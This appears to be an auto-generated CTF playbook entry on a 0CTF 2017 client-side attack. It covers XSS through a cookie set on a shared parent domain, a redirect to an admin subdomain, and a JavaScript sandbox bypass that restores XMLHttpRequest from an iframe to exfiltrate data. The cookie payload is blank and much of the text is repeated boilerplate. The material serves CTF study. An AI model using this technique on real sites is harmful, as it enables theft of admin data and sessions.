# CTF Web - Advanced Client-Side Attacks - Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3DE194B8CAA2B9EA`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#cross-origin-xss-via-shared-parent-domain-cookie-injection-0ctf-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(complicated xss): When an attacker-accessible page and the XSS target share a second-level domain (e.g., user.example.vip and admin.example.vip), cookies set with domain=.example.vip are sent to both subdomains. Inject an XSS payload via a cookie value on the attacker-accessible page, then redirect the victim to the admin interface where the cookie renders as XSS.

## Concept

Apply the documented Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (complicated xss): When an attacker-accessible page and the XSS target share a second-level domain (e.g., user.example.vip and admin.example.vip), cookies set with domain=.example.
- Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)

## Phases

### analysis: Recognize Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)

(complicated xss): When an attacker-accessible page and the XSS target share a second-level domain (e.g., user.example.vip and admin.example.vip), cookies set with domain=.example.vip are sent to both subdomains. Inject an XSS payload via a cookie value on the attacker-accessible page, then redirect the victim to the admin interface where the cookie renders as XSS.

### exploitation: Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)

Apply the documented cross-origin xss via shared parent domain cookie injection (0ctf 2017) technique with challenge-specific parameters and inspect the result.

```javascript
// On attacker-accessible subdomain: set cookie for shared parent domain
document.cookie = 'username=; path=/; domain=.example.invalid;';
// Redirect victim to admin interface on sibling subdomain
window.top.location = 'http://admin.example.invalid:8000';

// In payload.js: bypass sandbox by stealing XMLHttpRequest from iframe
var iframe = document.createElement('iframe');
iframe.src = 'about:blank';
document.body.appendChild(iframe);
window.XMLHttpRequest = iframe.contentWindow.XMLHttpRequest;
// Now use restored XMLHttpRequest to exfiltrate admin data
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#cross-origin-xss-via-shared-parent-domain-cookie-injection-0ctf-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
